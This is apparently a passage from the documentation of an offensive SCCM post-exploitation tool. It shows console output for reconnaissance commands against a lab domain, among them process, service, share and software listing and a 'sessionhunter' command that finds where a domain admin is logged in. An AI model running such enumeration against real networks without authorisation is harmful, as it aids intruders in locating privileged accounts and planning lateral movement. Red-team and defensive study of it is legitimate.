                    | <SYSTEM>\Path                     | <SYSTEM>\Path                     | Path                   | OK       | True             | <SYSTEM>                     |            
                    %SystemRoot%\system32;%SystemRoot%;%SystemRoot%\System32\Wbem;%SYSTEMROOT%\System32\WindowsPowerShell\v1.0\;%SYSTEMROOT%\System32\OpenSSH\ | DP       |                    
                    +-----------------------------------+-----------------------------------+------------------------+----------+------------------+------------------------------+------------
                    --------------------------------------------------------------------------------------------------------------------------------+----------+                               
                    | <SYSTEM>\PATHEXT                  | <SYSTEM>\PATHEXT                  | PATHEXT                | OK       | True             | <SYSTEM>                     |            
                    .COM;.EXE;.BAT;.CMD;.VBS;.VBE;.JS;.JSE;.WSF;.WSH;.MSC                                                                                      | DP       |                    
                    +-----------------------------------+-----------------------------------+------------------------+----------+------------------+------------------------------+------------
                    --------------------------------------------------------------------------------------------------------------------------------+----------+                               
                    | <SYSTEM>\PROCESSOR_ARCHITECTURE   | <SYSTEM>\PROCESSOR_ARCHITECTURE   | PROCESSOR_ARCHITECTURE | OK       | True             | <SYSTEM>                     | AMD64      
                    | DP       |                                                                                                                                                               
                    +-----------------------------------+-----------------------------------+------------------------+----------+------------------+------------------------------+------------
                    --------------------------------------------------------------------------------------------------------------------------------+----------+                               
                    | <SYSTEM>\PSModulePath             | <SYSTEM>\PSModulePath             | PSModulePath           | OK       | True             | <SYSTEM>                     |            
                    %ProgramFiles%\WindowsPowerShell\Modules;%SystemRoot%\system32\WindowsPowerShell\v1.0\Modules                                              | DP       |                    
                    +-----------------------------------+-----------------------------------+------------------------+----------+------------------+------------------------------+------------
                    --------------------------------------------------------------------------------------------------------------------------------+----------+                               
                    | <SYSTEM>\TEMP                     | <SYSTEM>\TEMP                     | TEMP                   | OK       | True             | <SYSTEM>                     |            
                    %SystemRoot%\TEMP                                                                                                                          | DP       |                    
                    +-----------------------------------+-----------------------------------+------------------------+----------+------------------+------------------------------+------------
                    --------------------------------------------------------------------------------------------------------------------------------+----------+                               
                    | <SYSTEM>\TMP                      | <SYSTEM>\TMP                      | TMP                    | OK       | True             | <SYSTEM>                     |            
                    %SystemRoot%\TEMP                                                                                                                          | DP       |                    
                    +-----------------------------------+-----------------------------------+------------------------+----------+------------------+------------------------------+------------
                    --------------------------------------------------------------------------------------------------------------------------------+----------+                               
                    | <SYSTEM>\USERNAME                 | <SYSTEM>\USERNAME                 | USERNAME               | OK       | True             | <SYSTEM>                     | SYSTEM     
                    | DP       |                                                                                                                                                               
                    +-----------------------------------+-----------------------------------+------------------------+----------+------------------+------------------------------+------------
                    --------------------------------------------------------------------------------------------------------------------------------+----------+                               
                    | <SYSTEM>\windir                   | <SYSTEM>\windir                   | windir                 | OK       | True             | <SYSTEM>                     |            
                    %SystemRoot%                                                                                                                               | DP       |                    
                    +-----------------------------------+-----------------------------------+------------------------+----------+------------------+------------------------------+------------
                    --------------------------------------------------------------------------------------------------------------------------------+----------+                               
                    | <SYSTEM>\NUMBER_OF_PROCESSORS     | <SYSTEM>\NUMBER_OF_PROCESSORS     | NUMBER_OF_PROCESSORS   | OK       | True             | <SYSTEM>                     | 2          
                    | DP       |                                                                                                                                                               
                    +-----------------------------------+-----------------------------------+------------------------+----------+------------------+------------------------------+------------
                    --------------------------------------------------------------------------------------------------------------------------------+----------+                               
                    | <SYSTEM>\PROCESSOR_LEVEL          | <SYSTEM>\PROCESSOR_LEVEL          | PROCESSOR_LEVEL        | OK       | True             | <SYSTEM>                     | 6          
                    | DP       |                                                                                                                                                               
                    +-----------------------------------+-----------------------------------+------------------------+----------+------------------+------------------------------+------------
                    --------------------------------------------------------------------------------------------------------------------------------+----------+                               
                    | <SYSTEM>\PROCESSOR_IDENTIFIER     | <SYSTEM>\PROCESSOR_IDENTIFIER     | PROCESSOR_IDENTIFIER   | OK       | True             | <SYSTEM>                     | Intel64    
                    Family 6 Model 140 Stepping 1, GenuineIntel                                                                                        | DP       |                            
                    +-----------------------------------+-----------------------------------+------------------------+----------+------------------+------------------------------+------------
                    --------------------------------------------------------------------------------------------------------------------------------+----------+                               
                    | <SYSTEM>\PROCESSOR_REVISION       | <SYSTEM>\PROCESSOR_REVISION       | PROCESSOR_REVISION     | OK       | True             | <SYSTEM>                     | 8c01       
                    | DP       |                                                                                                                                                               
                    +-----------------------------------+-----------------------------------+------------------------+----------+------------------+------------------------------+------------
                    --------------------------------------------------------------------------------------------------------------------------------+----------+                               
                    | <SYSTEM>\UATDATA                  | <SYSTEM>\UATDATA                  | UATDATA                | OK       | True             | <SYSTEM>                     |            
                    C:\Windows\CCM\UATData\D9F8C395-CAB8-491d-B8AC-179A1FE1BE77                                                                                | DP       |                    
                    +-----------------------------------+-----------------------------------+------------------------+----------+------------------+------------------------------+------------
                    --------------------------------------------------------------------------------------------------------------------------------+----------+                               
                    | NT AUTHORITY\SYSTEM\Path          | NT AUTHORITY\SYSTEM\Path          | Path                   | OK       | False            | NT AUTHORITY\SYSTEM          |            
                    %USERPROFILE%\AppData\Local\Microsoft\WindowsApps;                                                                                         | DP       |                    
                    +-----------------------------------+-----------------------------------+------------------------+----------+------------------+------------------------------+------------
                    --------------------------------------------------------------------------------------------------------------------------------+----------+                               
                    | NT AUTHORITY\SYSTEM\TEMP          | NT AUTHORITY\SYSTEM\TEMP          | TEMP                   | OK       | False            | NT AUTHORITY\SYSTEM          |            
                    %USERPROFILE%\AppData\Local\Temp                                                                                                           | DP       |                    
                    +-----------------------------------+-----------------------------------+------------------------+----------+------------------+------------------------------+------------
                    --------------------------------------------------------------------------------------------------------------------------------+----------+                               
                    | NT AUTHORITY\SYSTEM\TMP           | NT AUTHORITY\SYSTEM\TMP           | TMP                    | OK       | False            | NT AUTHORITY\SYSTEM          |            
                    %USERPROFILE%\AppData\Local\Temp                                                                                                           | DP       |                    
                    +-----------------------------------+-----------------------------------+------------------------+----------+------------------+------------------------------+------------
                    --------------------------------------------------------------------------------------------------------------------------------+----------+                               
                    | NT AUTHORITY\LOCAL SERVICE\Path   | NT AUTHORITY\LOCAL SERVICE\Path   | Path                   | OK       | False            | NT AUTHORITY\LOCAL SERVICE   |            
                    %USERPROFILE%\AppData\Local\Microsoft\WindowsApps;                                                                                         | DP       |                    
                    +-----------------------------------+-----------------------------------+------------------------+----------+------------------+------------------------------+------------
                    --------------------------------------------------------------------------------------------------------------------------------+----------+                               
                    | NT AUTHORITY\LOCAL SERVICE\TEMP   | NT AUTHORITY\LOCAL SERVICE\TEMP   | TEMP                   | OK       | False            | NT AUTHORITY\LOCAL SERVICE   |            
                    %USERPROFILE%\AppData\Local\Temp                                                                                                           | DP       |                    
                    +-----------------------------------+-----------------------------------+------------------------+----------+------------------+------------------------------+------------
                    --------------------------------------------------------------------------------------------------------------------------------+----------+                               
                    | NT AUTHORITY\LOCAL SERVICE\TMP    | NT AUTHORITY\LOCAL SERVICE\TMP    | TMP                    | OK       | False            | NT AUTHORITY\LOCAL SERVICE   |            
                    %USERPROFILE%\AppData\Local\Temp                                                                                                           | DP       |                    
                    +-----------------------------------+-----------------------------------+------------------------+----------+------------------+------------------------------+------------
                    --------------------------------------------------------------------------------------------------------------------------------+----------+                               
                    | NT AUTHORITY\NETWORK SERVICE\Path | NT AUTHORITY\NETWORK SERVICE\Path | Path                   | OK       | False            | NT AUTHORITY\NETWORK SERVICE |            
                    %USERPROFILE%\AppData\Local\Microsoft\WindowsApps;                                                                                         | DP       |                    
                    +-----------------------------------+-----------------------------------+------------------------+----------+------------------+------------------------------+------------
                    --------------------------------------------------------------------------------------------------------------------------------+----------+                               
                    | NT AUTHORITY\NETWORK SERVICE\TEMP | NT AUTHORITY\NETWORK SERVICE\TEMP | TEMP                   | OK       | False            | NT AUTHORITY\NETWORK SERVICE |            
                    %USERPROFILE%\AppData\Local\Temp                                                                                                           | DP       |                    
                    +-----------------------------------+-----------------------------------+------------------------+----------+------------------+------------------------------+------------
                    --------------------------------------------------------------------------------------------------------------------------------+----------+                               
                    | NT AUTHORITY\NETWORK SERVICE\TMP  | NT AUTHORITY\NETWORK SERVICE\TMP  | TMP                    | OK       | False            | NT AUTHORITY\NETWORK SERVICE |            
                    %USERPROFILE%\AppData\Local\Temp                                                                                                           | DP       |                    
                    +-----------------------------------+-----------------------------------+------------------------+----------+------------------+------------------------------+------------
                    --------------------------------------------------------------------------------------------------------------------------------+----------+                               
                    | DP\Administrator\Path             | DP\Administrator\Path             | Path                   | OK       | False            | DP\Administrator             |            
                    %USERPROFILE%\AppData\Local\Microsoft\WindowsApps;                                                                                         | DP       |                    
                    +-----------------------------------+-----------------------------------+------------------------+----------+------------------+------------------------------+------------
                    --------------------------------------------------------------------------------------------------------------------------------+----------+                               
                    | DP\Administrator\TEMP             | DP\Administrator\TEMP             | TEMP                   | OK       | False            | DP\Administrator             |            
                    %USERPROFILE%\AppData\Local\Temp                                                                                                           | DP       |                    
                    +-----------------------------------+-----------------------------------+------------------------+----------+------------------+------------------------------+------------
                    --------------------------------------------------------------------------------------------------------------------------------+----------+                               
                    | DP\Administrator\TMP              | DP\Administrator\TMP              | TMP                    | OK       | False            | DP\Administrator             |            
                    %USERPROFILE%\AppData\Local\Temp                                                                                                           | DP       |                    
                    +-----------------------------------+-----------------------------------+------------------------+----------+------------------+------------------------------+------------
                    --------------------------------------------------------------------------------------------------------------------------------+----------+                               
                    | LAB\Administrator\Path            | LAB\Administrator\Path            | Path                   | OK       | False            | LAB\Administrator            |            
                    %USERPROFILE%\AppData\Local\Microsoft\WindowsApps;                                                                                         | DP       |                    
                    +-----------------------------------+-----------------------------------+------------------------+----------+------------------+------------------------------+------------
                    --------------------------------------------------------------------------------------------------------------------------------+----------+                               
                    | LAB\Administrator\TEMP            | LAB\Administrator\TEMP            | TEMP                   | OK       | False            | LAB\Administrator            |            
                    %USERPROFILE%\AppData\Local\Temp                                                                                                           | DP       |                    
                    +-----------------------------------+-----------------------------------+------------------------+----------+------------------+------------------------------+------------
                    --------------------------------------------------------------------------------------------------------------------------------+----------+                               
                    | LAB\Administrator\TMP             | LAB\Administrator\TMP             | TMP                    | OK       | False            | LAB\Administrator            |            
                    %USERPROFILE%\AppData\Local\Temp                                                                                                           | DP       |                    
                    +-----------------------------------+-----------------------------------+------------------------+----------+------------------+------------------------------+------------
                    --------------------------------------------------------------------------------------------------------------------------------+----------+                               
(16777221) (C:\) >> 
```

# ipconfig
### Description
Run ipconfig on the interactive host and retrieve networking info.
### Usage
ipconfig
### Example
```
(16777221) (C:\) >> ipconfig 
[19:42:23] INFO     Tasked SCCM to run IPCONFIG.                                                                                                                                               
[19:42:27] INFO     Got OperationId 16779670. Sleeping 10 seconds to wait for host to call home.                                                                                               
[19:42:39] INFO     +------------------+--------------+--------------------------------------------+----------+---------------+----------------------+-----------------------------+----------+
                    | InterfaceAlias   | Name         | InterfaceDescription                       | Status   | IPV4Address   | IPV4DefaultGateway   | DNSServerList               | Device   |
                    +==================+==============+============================================+==========+===============+======================+=============================+==========+
                    | Ethernet0        | internal.lab | Intel(R) 82574L Gigabit Network Connection | Up       | 10.10.100.11  | 10.10.100.10         | 10.10.100.100; 10.10.100.10 | DP       |
                    +------------------+--------------+--------------------------------------------+----------+---------------+----------------------+-----------------------------+----------+
(16777221) (C:\) >> 
```

# list_disk
### Description

Lists available disk drives on the interactive system
### Usage
list_disk
### Example
```
(16777221) (C:\) >> list_disk 
[19:43:02] INFO     Tasked SCCM to show mounted drives on 16777221.                                                                                                                            
[19:43:04] INFO     Got OperationId 16779671. Sleeping 10 seconds to wait for host to call home.                                                                                               
[19:43:17] INFO     +------------------+-----------+------------+----------+                                                                                                                   
                    | Description      | Caption   | DeviceID   | Device   |                                                                                                                   
                    +==================+===========+============+==========+                                                                                                                   
                    | Local Fixed Disk | C:        | C:         | DP       |                                                                                                                   
                    +------------------+-----------+------------+----------+                                                                                                                   
                    | CD-ROM Disc      | nan       | D:         | DP       |                                                                                                                   
                    +------------------+-----------+------------+----------+                                                                                                                   
(16777221) (C:\) >> 
```

# ls
### Description
Will list the contents of the current directory represented on the command line. Defaults to C:\. You must issue a cd command to another known directory (i.e. `cd C:\Users` to list the contents of that Users directory and so on.
### Usage
ls
### Example
```
(16777221) (C:\) >> ls
[19:43:31] INFO     Tasked SCCM to list files in C:\.                                                                                                                                          
[19:43:33] INFO     Got OperationId 16779672. Sleeping 10 seconds to wait for host to call home.                                                                                               
[19:43:47] INFO     +------------------------------+--------+---------------------+--------+----------+                                                                                        
                    | FileName                     | Mode   | LastWriteTime       |   Size | Device   |                                                                                        
                    +==============================+========+=====================+========+==========+                                                                                        
                    | C:\$Recycle.Bin              | d--hs- | 2024-01-27 06:07:22 |      1 | DP       |                                                                                        
                    +------------------------------+--------+---------------------+--------+----------+                                                                                        
                    | C:\$WinREAgent               | d--h-- | 2024-01-27 14:07:43 |      1 | DP       |                                                                                        
                    +------------------------------+--------+---------------------+--------+----------+                                                                                        
                    | C:\Documents and Settings    | d--hsl | 2024-01-27 21:59:32 |      1 | DP       |                                                                                        
                    +------------------------------+--------+---------------------+--------+----------+                                                                                        
                    | C:\inetpub                   | d----- | 2024-01-27 20:31:16 |      1 | DP       |                                                                                        
                    +------------------------------+--------+---------------------+--------+----------+                                                                                        
                    | C:\PerfLogs                  | d----- | 2021-05-08 08:20:24 |      1 | DP       |                                                                                        
                    +------------------------------+--------+---------------------+--------+----------+                                                                                        
                    | C:\Program Files             | d-r--- | 2024-01-27 16:25:43 |      1 | DP       |                                                                                        
                    +------------------------------+--------+---------------------+--------+----------+                                                                                        
                    | C:\Program Files (x86)       | d----- | 2021-05-08 09:40:21 |      1 | DP       |                                                                                        
                    +------------------------------+--------+---------------------+--------+----------+                                                                                        
                    | C:\ProgramData               | d--h-- | 2024-01-27 18:18:42 |      1 | DP       |                                                                                        
                    +------------------------------+--------+---------------------+--------+----------+                                                                                        
                    | C:\Recovery                  | d--hs- | 2024-01-27 21:59:42 |      1 | DP       |                                                                                        
                    +------------------------------+--------+---------------------+--------+----------+                                                                                        
                    | C:\SCCMContentLib            | d----- | 2024-02-07 06:00:41 |      1 | DP       |                                                                                        
                    +------------------------------+--------+---------------------+--------+----------+                                                                                        
                    | C:\SMSPKGC$                  | d----- | 2024-02-07 06:00:46 |      1 | DP       |                                                                                        
                    +------------------------------+--------+---------------------+--------+----------+                                                                                        
                    | C:\SMSSIG$                   | d----- | 2024-02-07 06:00:50 |      1 | DP       |                                                                                        
                    +------------------------------+--------+---------------------+--------+----------+                                                                                        
                    | C:\SMS_DP$                   | d----- | 2024-02-07 06:00:57 |      1 | DP       |                                                                                        
                    +------------------------------+--------+---------------------+--------+----------+                                                                                        
                    | C:\System Volume Information | d--hs- | 2024-01-27 05:50:36 |      1 | DP       |                                                                                        
                    +------------------------------+--------+---------------------+--------+----------+                                                                                        
                    | C:\Users                     | d-r--- | 2024-01-27 06:07:15 |      1 | DP       |                                                                                        
                    +------------------------------+--------+---------------------+--------+----------+                                                                                        
                    | C:\Windows                   | d----- | 2024-02-07 06:00:30 |      1 | DP       |                                                                                        
                    +------------------------------+--------+---------------------+--------+----------+                                                                                        
(16777221) (C:\) >> 
```

# osinfo
### Description 
Query operating system and architecture info for the interactive device
### Usage
### Example
```
(16777221) (C:\) >> osinfo
[19:45:22] INFO     Tasked SCCM to show system info of 16777221.                                                                                                                               
[19:45:25] INFO     Got OperationId 16779673. Sleeping 10 seconds to wait for host to call home.                                                                                               
[19:45:35] INFO     +---------------------------------------------------+------------+------------------+----------+                                                                           
                    | Caption                                           | Version    | OSArchitecture   | Device   |                                                                           
                    +===================================================+============+==================+==========+                                                                           
                    | Microsoft Windows Server 2022 Standard Evaluation | 10.0.20348 | 64-bit           | DP       |                                                                           
                    +---------------------------------------------------+------------+------------------+----------+ 
```

# ps
### Description
List current running processes for the interactive device
### Usage
ps
### Example
```
(16777221) (C:\) >> ps
[19:45:52] INFO     Tasked SCCM to list processes.                                                                                                                                             
[19:45:53] INFO     Got OperationId 16779674. Sleeping 10 seconds to wait for host to call home.                                                                                               
[19:46:04] INFO     No results yet, sleeping 10 seconds.                                                                                                                                       
[19:46:16] INFO     +---------------------+-------------+---------------------+------------------+---------------+----------+                                                                  
                    | Name                |   ProcessId | CreationDate        |   WorkingSetSize |   HandleCount | Device   |                                                                  
                    +=====================+=============+=====================+==================+===============+==========+                                                                  
                    | System Idle Process |           0 | 2024-01-30 02:48:49 |             8192 |             0 | DP       |                                                                  
                    +---------------------+-------------+---------------------+------------------+---------------+----------+                                                                  
                    | System              |           4 | 2024-01-30 02:48:49 |           151552 |          1420 | DP       |                                                                  
                    +---------------------+-------------+---------------------+------------------+---------------+----------+                                                                  
                    | Registry            |         100 | 2024-01-30 02:48:43 |         75931648 |             0 | DP       |                                                                  
                    +---------------------+-------------+---------------------+------------------+---------------+----------+                                                                  
                    | smss.exe            |         300 | 2024-01-30 02:48:49 |          1298432 |            57 | DP       |                                                                  
                    +---------------------+-------------+---------------------+------------------+---------------+----------+                                                                  
                    | csrss.exe           |         408 | 2024-01-30 02:48:50 |          6266880 |           385 | DP       |                                                                  
                    +---------------------+-------------+---------------------+------------------+---------------+----------+                                                                  
                    | csrss.exe           |         504 | 2024-01-30 02:48:50 |          5976064 |           166 | DP       |                                                                  
                    +---------------------+-------------+---------------------+------------------+---------------+----------+                                                                  
                    | wininit.exe         |         512 | 2024-01-30 02:48:50 |          7131136 |           152 | DP       |                                                                  
                    +---------------------+-------------+---------------------+------------------+---------------+----------+                                                                  
                    | winlogon.exe        |         568 | 2024-01-30 02:48:50 |         10612736 |           200 | DP       |                                                                  
                    +---------------------+-------------+---------------------+------------------+---------------+----------+                                                                  
                    | services.exe        |         636 | 2024-01-30 02:48:50 |         12730368 |           394 | DP       |                                                                  
                    +---------------------+-------------+---------------------+------------------+---------------+----------+                                                                  
                    | lsass.exe           |         656 | 2024-01-30 02:48:50 |         20844544 |          1136 | DP       |                                                                  
                    +---------------------+-------------+---------------------+------------------+---------------+----------+                                                                  
                   
[------snipped for brevity------]
                                                                
(16777221) (C:\) >> 
```

# services
### Description
List current running services on the interactive device
### Usage
services
### Example
```
(16777221) (C:\) >> services 
[19:47:25] INFO     Tasked SCCM to list services.                                                                                                                                                                                      
[19:47:27] INFO     Got OperationId 16779676. Sleeping 10 seconds to wait for host to call home.                                                                                                                                       
[19:47:38] INFO     +------------------------------------------+------------------------------------------------------------------------------------------+-------------+---------------+-----------+----------+                       
                    | Name                                     | PathName                                                                                 |   ProcessId | ServiceType   | Started   | Device   |                       
                    +==========================================+==========================================================================================+=============+===============+===========+==========+                       
                    | AJRouter                                 | C:\Windows\system32\svchost.exe -k LocalServiceNetworkRestricted -p                      |           0 | Share Process | False     | DP       |                       
                    +------------------------------------------+------------------------------------------------------------------------------------------+-------------+---------------+-----------+----------+                       
                    | ALG                                      | C:\Windows\System32\alg.exe                                                              |           0 | Own Process   | False     | DP       |                       
                    +------------------------------------------+------------------------------------------------------------------------------------------+-------------+---------------+-----------+----------+                       
                    | AppHostSvc                               | C:\Windows\system32\svchost.exe -k apphost                                               |        1172 | Share Process | True      | DP       |                       
                    +------------------------------------------+------------------------------------------------------------------------------------------+-------------+---------------+-----------+----------+                       
                    | AppIDSvc                                 | C:\Windows\system32\svchost.exe -k LocalServiceNetworkRestricted -p                      |           0 | Share Process | False     | DP       |                       
                    +------------------------------------------+------------------------------------------------------------------------------------------+-------------+---------------+-----------+----------+                       
                    | Appinfo                                  | C:\Windows\system32\svchost.exe -k netsvcs -p                                            |           0 | Share Process | False     | DP       |                       
                    +------------------------------------------+------------------------------------------------------------------------------------------+-------------+---------------+-----------+----------+                       
                    | AppMgmt                                  | C:\Windows\system32\svchost.exe -k netsvcs -p                                            |           0 | Share Process | False     | DP       |                       
                    +------------------------------------------+------------------------------------------------------------------------------------------+-------------+---------------+-----------+----------+  
[--------snipped for brevity----------]
                   
(16777221) (C:\) >> 
```

# sessionhunter
### Description 
You must interact with a machine or a collection to run this command. Sessionhunter will try to locate any devices where the target user account is signed in.

### Usage

```
() (C:\) >> help sessionhunter 
usage: sessionhunter [-h] user

positional arguments:
  user        Target user to find sessions for

options:
  -h, --help  show this help message and exit
```

### Example
1. Find a target collection to interact with.

```
() (C:\) >> get_collection *
[15:20:40] INFO     +----------------+---------------+--------------------------------+                                                                                                                                  
                    | CollectionID   |   MemberCount | Name                           |                                                                                                                                  
                    +================+===============+================================+                                                                                                                                  
                    | SMS00001       |            12 | All Systems                    |                                                                                                                                  
                    +----------------+---------------+--------------------------------+                                                                                                                                  
                    | SMS00002       |             7 | All Users                      |                                                                                                                                  
                    +----------------+---------------+--------------------------------+                                                                                                                                  
                    | SMS00003       |            21 | All User Groups                |                                                                                                                                  
                    +----------------+---------------+--------------------------------+                                                                                                                                  
                    | SMS00004       |            28 | All Users and User Groups      |                                                                                                                                  
                    +----------------+---------------+--------------------------------+                                                                                                                                  
                    | SMSOTHER       |             0 | All Custom Resources           |                                                                                                                                  
                    +----------------+---------------+--------------------------------+                                                                                                                                  
                    | SMS000US       |             2 | All Unknown Computers          |                                                                                                                                  
                    +----------------+---------------+--------------------------------+                                                                                                                                  
                    | SMS000PS       |             1 | All Provisioning Devices       |                                                                                                                                  
                    +----------------+---------------+--------------------------------+                                                                                                                                  
                    | SMS000KM       |             0 | Co-management Eligible Devices |                                                                                                                                  
                    +----------------+---------------+--------------------------------+                                                                                                                                  
                    | SMSDM001       |             0 | All Mobile Devices             |                                                                                                                                  
                    +----------------+---------------+--------------------------------+                                                                                                                                  
                    | SMSDM003       |             8 | All Desktop and Server Clients |                                                                                                                                  
                    +----------------+---------------+--------------------------------+                                                                                                                                  
                    | 12300014       |             0 | Crowdstrike Missing            |                                                                                                                                  
                    +----------------+---------------+--------------------------------+                                                                                                                                  
() (C:\) >> 
```
2. Interact with chosen CollectionID

```
() (C:\) >> interact SMS00001
(SMS00001) (C:\) >> 
```

3. Find devices where the target account has a current session

```
(SMS00001) (C:\) >> sessionhunter domainadmin
[15:21:21] INFO     Got OperationId 16777411. Sleeping 10 seconds to wait for host to call home.                                                                                                                         
[15:21:32] INFO     No results yet, sleeping 10 seconds.                                                                                                                                                                 
[15:21:42] INFO     No results yet, sleeping 10 seconds.                                                                                                                                                                 
[15:21:53] INFO                                                                                                                                                                                                          
[15:21:53] INFO     +----------------------------+-----------+                                                                                                                                                           
                    | UserName                   | Device    |                                                                                                                                                           
                    +============================+===========+                                                                                                                                                           
                    | unsigned-sh0rt\domainadmin | SCCM-MGMT |                                                                                                                                                           
                    +----------------------------+-----------+                                                                                                                                                           
[15:21:53] INFO                                                                                                                                                                                                          
[15:21:53] INFO     +----------------------------+--------------+                                                                                                                                                        
                    | UserName                   | Device       |                                                                                                                                                        
                    +============================+==============+                                                                                                                                                        
                    | unsigned-sh0rt\domainadmin | SCCM-SITESRV |                                                                                                                                                        
                    +----------------------------+--------------+                                                                                                                                                        
[15:21:53] INFO     +----------------------------+----------+                                                                                                                                                            
                    | UserName                   | Device   |                                                                                                                                                            
                    +============================+==========+                                                                                                                                                            
                    | unsigned-sh0rt\domainadmin | SCCM-SQL |                                                                                                                                                            
                    +----------------------------+----------+   
```

# sessions
### Description
List active sessions on the interactive device
### Usage
sessions
### Example
```
(16777221) (C:\) >> sessions
[19:50:29] INFO     Tasked SCCM to show users currently signed in to 16777221.                                                                                                                                                         
[19:50:31] INFO     Got OperationId 16779679. Sleeping 10 seconds to wait for host to call home.                                                                                                                                       
[19:50:41] INFO     +---------------------+----------+                                                                                                                                                                                 
                    | UserName            | Device   |                                                                                                                                                                                 
                    +=====================+==========+                                                                                                                                                                                 
                    | DP\DefaultAppPool   | DP       |                                                                                                                                                                                 
                    +---------------------+----------+                                                                                                                                                                                 
                    | DP\IUSR             | DP       |                                                                                                                                                                                 
                    +---------------------+----------+                                                                                                                                                                                 
                    | DP\LOCAL SERVICE    | DP       |                                                                                                                                                                                 
                    +---------------------+----------+                                                                                                                                                                                 
                    | DP\NETWORK SERVICE  | DP       |                                                                                                                                                                                 
                    +---------------------+----------+                                                                                                                                                                                 
                    | LAB\Administrator   | DP       |                                                                                                                                                                                 
                    +---------------------+----------+                                                                                                                                                                                 
                    | NT AUTHORITY\SYSTEM | DP       |                                                                                                                                                                                 
                    +---------------------+----------+                                                                                                                                                                                 
(16777221) (C:\) >> 
```
# shares
### Description 
List all available file shares on the interactive device
### Usage
shares
### Example
```
(16777221) (C:\) >> shares
[19:51:39] INFO     Tasked SCCM to list file shares.                                                                                                                                                                                   
[19:51:41] INFO     Got OperationId 16779680. Sleeping 10 seconds to wait for host to call home.                                                                                                                                       
[19:51:52] INFO     +-----------------+------------------------------------------------------------------+-------------------+------------+----------------+----------+                                                                
                    | Name            | Description                                                      | Path              |       Type | AllowMaximum   | Device   |                                                                
                    +=================+==================================================================+===================+============+================+==========+                                                                
                    | ADMIN$          | Remote Admin                                                     | C:\Windows        | 2147483648 | True           | DP       |                                                                
                    +-----------------+------------------------------------------------------------------+-------------------+------------+----------------+----------+                                                                
                    | C$              | Default share                                                    | C:\               | 2147483648 | True           | DP       |                                                                
                    +-----------------+------------------------------------------------------------------+-------------------+------------+----------------+----------+                                                                
                    | IPC$            | Remote IPC                                                       |                   | 2147483651 | True           | DP       |                                                                
                    +-----------------+------------------------------------------------------------------+-------------------+------------+----------------+----------+                                                                
                    | SCCMContentLib$ | 'Configuration Manager' Content Library for site LAB (1/27/2024) | C:\SCCMContentLib |          0 | True           | DP       |                                                                
                    +-----------------+------------------------------------------------------------------+-------------------+------------+----------------+----------+                                                                
                    | SMSPKGC$        | SMS Site LAB DP 1/27/2024                                        | C:\SMSPKGC$       |          0 | True           | DP       |                                                                
                    +-----------------+------------------------------------------------------------------+-------------------+------------+----------------+----------+                                                                
                    | SMSSIG$         | SMS Site LAB DP 1/27/2024                                        | C:\SMSSIG$        |          0 | True           | DP       |                                                                
                    +-----------------+------------------------------------------------------------------+-------------------+------------+----------------+----------+                                                                
                    | SMS_DP$         | SMS Site LAB DP 1/27/2024                                        | C:\SMS_DP$        |          0 | True           | DP       |                                                                
                    +-----------------+------------------------------------------------------------------+-------------------+------------+----------------+----------+  
```

# software
### Description
List currently installed software on the interactive device
### Usage
software
### Example
```
(16777221) (C:\) >> software 
[19:52:10] INFO     Tasked SCCM to list software installed 16777221.                                                                                                                                                                   
[19:52:12] INFO     Got OperationId 16779681. Sleeping 10 seconds to wait for host to call home.                                                                                                                                       
[19:52:23] INFO     +--------------------------------------------------------------------+-----------------------+------------------+----------+                                                                                       
                    | ProductName                                                        | Publisher             | ProductVersion   | Device   |                                                                                       
                    +====================================================================+=======================+==================+==========+                                                                                       
                    | VMware Tools                                                       | VMware, Inc.          | 12.0.0.19345655  | DP       |                                                                                       
                    +--------------------------------------------------------------------+-----------------------+------------------+----------+                                                                                       
                    | Microsoft Visual C++ 2019 X64 Additional Runtime - 14.29.30133     | Microsoft Corporation | 14.29.30133      | DP       |                                                                                       
                    +--------------------------------------------------------------------+-----------------------+------------------+----------+                                                                                       
                    | Microsoft Visual C++ 2019 X64 Minimum Runtime - 14.29.30133        | Microsoft Corporation | 14.29.30133      | DP       |                                                                                       
                    +--------------------------------------------------------------------+-----------------------+------------------+----------+                                                                                       
                    | Microsoft Visual C++ 2019 X86 Additional Runtime - 14.29.30133     | Microsoft Corporation | 14.29.30133      | DP       |                                                                                       
                    +--------------------------------------------------------------------+-----------------------+------------------+----------+                                                                                       
                    | Microsoft Policy Platform                                          | Microsoft Corporation | 68.1.9086.1017   | DP       |                                                                                       
                    +--------------------------------------------------------------------+-----------------------+------------------+----------+                                                                                       
                    | Microsoft Visual C++ 2019 X86 Minimum Runtime - 14.29.30133        | Microsoft Corporation | 14.29.30133      | DP       |                                                                                       
                    +--------------------------------------------------------------------+-----------------------+------------------+----------+                                                                                       
                    | Configuration Manager Client                                       | Microsoft Corporation | 5.00.9106.1000   | DP       |                                                                                       
                    +--------------------------------------------------------------------+-----------------------+------------------+----------+                                                                                       
                    | Microsoft Edge                                                     | Microsoft Corporation | 121.0.2277.106   | DP       |                                                                                       
                    +--------------------------------------------------------------------+-----------------------+------------------+----------+                                                                                       
                    | Microsoft Edge Update                                              |                       | 1.3.183.29       | DP       |                                                                                       
                    +--------------------------------------------------------------------+-----------------------+------------------+----------+                                                                                       
                    | Microsoft Visual C++ 2015-2019 Redistributable (x64) - 14.29.30133 | Microsoft Corporation | 14.29.30133.0    | DP       |                                                                                       
                    +--------------------------------------------------------------------+-----------------------+------------------+----------+                                                                                       
                    | Microsoft Visual C++ 2015-2019 Redistributable (x86) - 14.29.30133 | Microsoft Corporation | 14.29.30133.0    | DP       |                                                                                       
                    +--------------------------------------------------------------------+-----------------------+------------------+----------+                                                                                       
                    | Microsoft Windows Server 2022 Standard Evaluation                  | Microsoft Corporation | 10.0.20348       | DP       |                                                                                       
                    +--------------------------------------------------------------------+-----------------------+------------------+----------+                                                                                       
(16777221) (C:\) >> 
```







